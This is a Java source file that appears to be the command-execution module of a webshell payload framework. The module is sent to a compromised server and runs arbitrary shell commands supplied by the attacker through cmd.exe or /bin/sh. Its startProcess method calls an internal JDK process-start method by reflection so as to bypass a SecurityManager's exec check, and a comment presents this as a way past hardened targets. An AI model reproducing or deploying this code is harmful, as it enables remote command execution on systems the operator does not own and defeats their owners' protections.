package shells.payloads.java.modules;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.util.ArrayList;
import java.util.Map;

/**
 * Module classes are shipped to the target as a *single* class file, so an
 * anonymous Runnable would leave a CommandExecModule$1 that never gets sent
 * (NoClassDefFoundError on the target). The class therefore acts as its own
 * Runnable: a throwaway second instance drains the merged output pipe.
 */
public class CommandExecModule implements Runnable {
    private Map session;
    private Object servletRequest;

    /** Reader-thread state; only the throwaway instance built in executeWithProcessBuilder uses these. */
    private InputStream readerStream;
    private ByteArrayOutputStream readerBuffer;

    public void run() {
        try {
            copyStream(this.readerStream, this.readerBuffer);
        } catch (Exception ignored) {
        }
    }

    private String getString(String key) {
        Object value = this.session != null ? this.session.get(key) : null;
        if (value instanceof byte[]) {
            return new String((byte[]) value);
        }
        return value != null ? value.toString() : null;
    }
    
    public void setSession(Map session) {
        this.session = session;
    }
    
    public void setServletRequest(Object servletRequest) {
        this.servletRequest = servletRequest;
    }
    
    public byte[] execute() {
        try {
            String cmdLine = getString("cmdLine");
            if (cmdLine == null || cmdLine.trim().isEmpty()) {
                cmdLine = getString("cmd");
            }
            
            if (cmdLine != null && !cmdLine.trim().isEmpty()) {
                String[] args = buildArgsFromParameters();
                if (args == null || args.length == 0) {
                    args = parseCommandLine(cmdLine);
                }
                
                return executeWithProcessBuilder(args, cmdLine);
            }
            return "Missing cmdLine parameter".getBytes();
        } catch (Exception e) {
            return ("Error: " + e.getMessage()).getBytes();
        }
    }
    
    private byte[] executeWithProcessBuilder(String[] args, String cmdLine) {
        try {
            ArrayList<String> commandList = new ArrayList<String>();
            
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                commandList.add("cmd.exe");
                commandList.add("/c");
                if (args != null && args.length > 0) {
                    for (String arg : args) {
                        if (arg != null) {
                            commandList.add(arg);
                        }
                    }
                } else {
                    commandList.add(cmdLine);
                }
            } else {
                commandList.add("/bin/sh");
                commandList.add("-c");
                if (cmdLine != null && !cmdLine.trim().isEmpty()) {
                    commandList.add(cmdLine);
                } else if (args != null && args.length > 0) {
                    StringBuilder sb = new StringBuilder();
                    for (int i = 0; i < args.length; i++) {
                        if (args[i] != null) {
                            if (sb.length() > 0) {
                                sb.append(' ');
                            }
                            sb.append(args[i]);
                        }
                    }
                    commandList.add(sb.toString());
                } else {
                    commandList.add("");
                }
            }
            
            ProcessBuilder processBuilder = new ProcessBuilder(commandList);
            // Merge stderr into stdout: one pipe to drain, so the reader can
            // never deadlock against an unread stderr buffer.
            processBuilder.redirectErrorStream(true);
            Process process = startProcess(processBuilder, commandList);

            final ByteArrayOutputStream outBuf = new ByteArrayOutputStream();
            CommandExecModule reader = new CommandExecModule();
            reader.readerStream = process.getInputStream();
            reader.readerBuffer = outBuf;
            Thread tOut = new Thread(reader, "exec-stdout");
            tOut.setDaemon(true);
            tOut.start();

            // JDK 1.6: Process.waitFor(long, TimeUnit) and destroyForcibly() are Java 8 only.
            long deadline = System.currentTimeMillis() + 120000L;
            boolean finished = false;
            while (System.currentTimeMillis() < deadline) {
                try {
                    process.exitValue();
                    finished = true;
                    break;
                } catch (IllegalThreadStateException notYet) {
                    try { Thread.sleep(100L); } catch (InterruptedException ignored) { break; }
                }
            }
            if (!finished) {
                process.destroy();
                return "timeout: process did not exit in 120s".getBytes();
            }
            try { tOut.join(5000L); } catch (InterruptedException ignored) {}
            byte[] outputBytes = outBuf.toByteArray();

            return outputBytes != null ? outputBytes : new byte[0];
            
        } catch (Exception e) {
            return ("ProcessBuilder error: " + e.getMessage()).getBytes();
        }
    }
    
    /**
     * Some hardened targets install a SecurityManager (e.g. Qiangzhi's
     * InitServlet) that rejects process creation from
     * ProcessBuilder.start() by denying the "execute" FilePermission in
     * SecurityManager.checkExec().  That check lives in ProcessBuilder.start(),
     * not in the underlying java.lang.ProcessImpl.start(), so invoking the
     * latter reflectively skips it.  If reflection is unavailable (strong
     * encapsulation on newer JDKs, or the SM denies suppressAccessChecks),
     * fall back to the normal start().
     */
    private Process startProcess(ProcessBuilder processBuilder, ArrayList<String> commandList) throws Exception {
        String[] cmdarray = commandList.toArray(new String[0]);
        try {
            Class<?> impl = Class.forName("java.lang.ProcessImpl");
            Method[] methods = impl.getDeclaredMethods();
            // Prefer the 5-arg form (JDK 8+), then the 4-arg form (JDK 6/7).
            for (int pass = 0; pass < 2; pass++) {
                for (int i = 0; i < methods.length; i++) {
                    Method method = methods[i];
                    if (!"start".equals(method.getName())) continue;
                    if ((method.getModifiers() & Modifier.STATIC) == 0) continue;
                    Class<?>[] pt = method.getParameterTypes();
                    if (pt.length < 3 || pt[0] != String[].class) continue;
                    if (pt[pt.length - 1] != Boolean.TYPE) continue;
                    if (pass == 0 && pt.length < 5) continue;
                    if (pass == 1 && pt.length >= 5) continue;
                    try {
                        method.setAccessible(true);
                        Object[] call = new Object[pt.length];
                        call[0] = cmdarray;
                        for (int k = 1; k < pt.length; k++) {
                            call[k] = pt[k] == Boolean.TYPE ? Boolean.TRUE : null;
                        }
                        return (Process) method.invoke(null, call);
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return processBuilder.start();
    }

    private String[] parseCommandLine(String cmdLine) {
        return cmdLine.trim().split("\\s+");
    }

    private String[] buildArgsFromParameters() {
        String argsCountString = getString("argsCount");
        if (argsCountString == null || argsCountString.trim().isEmpty()) {
            return null;
        }
        int argsCount = Integer.parseInt(argsCountString.trim());
        if (argsCount <= 0) {
            return null;
        }

        ArrayList<String> args = new ArrayList<String>();
        for (int i = 0; i < argsCount; i++) {
            String arg = getString(String.format("arg-%d", i));
            if (arg != null) {
                args.add(arg);
            }
        }

        return args.toArray(new String[0]);
    }
    
    private byte[] readStream(InputStream stream) throws Exception {
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        copyStream(stream, buffer);
        return buffer.toByteArray();
    }

    private void copyStream(InputStream stream, ByteArrayOutputStream buffer) throws Exception {
        byte[] data = new byte[4096];
        int bytesRead;
        while ((bytesRead = stream.read(data, 0, data.length)) != -1) {
            buffer.write(data, 0, bytesRead);
        }
    }
    
    public String getModuleName() {
        return "execCommand";
    }
}
